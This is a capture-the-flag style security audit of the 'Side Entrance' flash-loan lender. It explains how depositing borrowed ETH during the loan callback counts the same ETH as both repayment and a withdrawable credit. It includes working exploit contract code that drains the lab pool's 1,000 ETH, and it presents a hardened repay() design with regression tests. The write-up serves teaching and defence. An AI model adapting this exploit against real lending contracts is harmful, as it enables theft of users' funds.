# Side Entrance — Security Audit and Complete Solution

## Executive summary

The Side Entrance lender verifies a flash loan only by comparing its ETH balance before and after the borrower callback. Its public `deposit()` function also increases the pool's ETH balance, but records an equal amount in `balances[msg.sender]` as a withdrawable credit. A borrower can therefore call `deposit()` during the flash-loan callback with the borrowed ETH: the loan appears repaid, while the borrower receives a claim against the pool for the same amount.

The attacker borrows all 1,000 ETH, deposits it back during the callback, then calls `withdraw()` to redeem the credit and forwards the ETH to recovery. The hardened implementation makes repayment a distinct operation with a strict loan state machine. Repayment can only come from the active borrower, must equal the outstanding amount, and never creates a deposit balance.

## Assessment details

| Field | Value |
| --- | --- |
| Challenge | Side Entrance |
| Solidity | `0.8.25` |
| Framework | Foundry |
| Assets at risk | 1,000 ETH |
| Exploit transactions | 1 |
| Overall severity | Critical |

## Scope

### Vulnerable implementation

- [`SideEntranceLenderPool.sol`](../../src/side-entrance/SideEntranceLenderPool.sol)
- [`SideEntrance.t.sol`](../../test/side-entrance/SideEntrance.t.sol) — complete exploit

### Remediation

- [`SideEntranceLenderPool.sol`](<../../src/side-entrance - fixed/SideEntranceLenderPool.sol>) — stateful ETH repayment flow
- [`SideEntranceFixed.t.sol`](../../test/side-entrance/SideEntranceFixed.t.sol) — remediation regression suite

## System model

The pool accepts ETH deposits and records each depositor's balance in `balances`. A depositor may later withdraw the recorded amount. The pool also gives the calling contract an ETH flash loan through `execute()` and expects the ETH balance to be restored before `flashLoan` returns.

The problem is that a balance increase has two different meanings in this design: it can be loan repayment, or it can be a new user deposit. The original implementation treats a callback deposit as both at once.

## Finding

### SE-01 — Loan repayment can be converted into a withdrawable deposit

**Severity:** Critical  
**Impact:** Complete loss of the pool's 1,000 ETH balance

The vulnerable pool records deposits as user liabilities:

```solidity
function deposit() external payable {
    balances[msg.sender] += msg.value;
}
```

Its flash-loan check observes only raw ETH:

```solidity
uint256 balanceBefore = address(this).balance;
IFlashLoanEtherReceiver(msg.sender).execute{value: amount}();

if (address(this).balance < balanceBefore) revert RepayFailed();
```

During `execute()`, the borrower deposits the borrowed ETH back into the pool. This restores the balance required by the loan check, but it also creates a withdrawal balance for the attacker. The pool then owes the attacker the full amount it just treated as repayment.

`withdraw()` uses checks-effects-interactions correctly by deleting the balance before sending ETH, so reentrancy is not the issue. The failure is accounting: one transfer of ETH is counted simultaneously as loan repayment and as a deposit liability.

## Complete exploit

The attack contract deposits the entire loan during the callback:

```solidity
function attack(uint256 amount) external {
    pool.flashLoan(amount);
}

function execute() external payable {
    pool.deposit{value: msg.value}();
}
```

After the loan's balance check passes, it withdraws the credited balance and sends it to recovery:

```solidity
function transferToRecover(address payable recovery) external {
    pool.withdraw();
    (bool success,) = recovery.call{value: address(this).balance}("");
    require(success, "Recovery failed");
}
```

The complete working proof of concept is in [`SideEntrance.t.sol`](../../test/side-entrance/SideEntrance.t.sol).

## Attack state transition

| Stage | Pool ETH balance | Attacker deposit credit | Recovery ETH balance |
| --- | ---: | ---: | ---: |
| Initial state | 1,000 ETH | 0 ETH | 0 ETH |
| After loan transfer | 0 ETH | 0 ETH | 0 ETH |
| After callback deposit | 1,000 ETH | 1,000 ETH | 0 ETH |
| After withdrawal | 0 ETH | 0 ETH | 1,000 ETH |

## Remediation design

The hardened pool makes its accounting domains explicit:

- `deposit()` creates a withdrawable balance only when no flash loan is active.
- `flashLoan()` records the active borrower and exact `amountOwed` before making the callback.
- `repay()` is the only repayment path. It accepts ETH only from the active borrower and only for the exact outstanding amount.
- `repay()` clears the amount owed but does not touch `balances`.
- The loan reverts unless the exact debt is cleared and the pool's ETH balance returns to its pre-loan level.

The key separation is:

```solidity
function repay() external payable {
    if (!loanActive) revert NoActiveFlashLoan();
    if (msg.sender != activeBorrower) revert UnauthorizedBorrower();
    if (msg.value != amountOwed) revert InvalidRepaymentAmount();

    amountOwed = 0;
}
```

This permits an ETH-native flash-loan API while ensuring repayment never becomes a user asset claim. For a production protocol that already uses ERC-20 assets, lending WETH through an ERC-3156 flow with `transferFrom` repayment is another strong design.

## Verification

Run the exploit against the vulnerable pool:

```bash
forge test --match-path 'test/side-entrance/SideEntrance.t.sol' -vv
```

Run the remediation suite:

```bash
forge test --match-path 'test/side-entrance/SideEntranceFixed.t.sol' -vv
```

The fixed suite verifies:

| Test | Security property |
| --- | --- |
| `test_flashLoanIsRepaidWithoutCreatingDepositCredit` | A valid repayment restores the pool but creates no withdrawal claim. |
| `test_originalDepositDuringFlashLoanExploitReverts` | The original callback deposit path is blocked. |
| `test_underpaymentRevertsAndRestoresPoolBalance` | Partial repayment cannot complete a loan. |
| `test_regularDepositsRemainWithdrawableOutsideFlashLoans` | Normal deposit and withdrawal behavior remains available. |

## Conclusion

The balance-before/balance-after check is insufficient when the pool also has user-crediting deposit functions. Flash-loan repayment must be tracked separately from depositor liabilities. The fixed state machine preserves normal ETH deposits and flash loans without allowing repayment to be redeemed as a withdrawal.

[← Back to the challenge index](../../README.md)
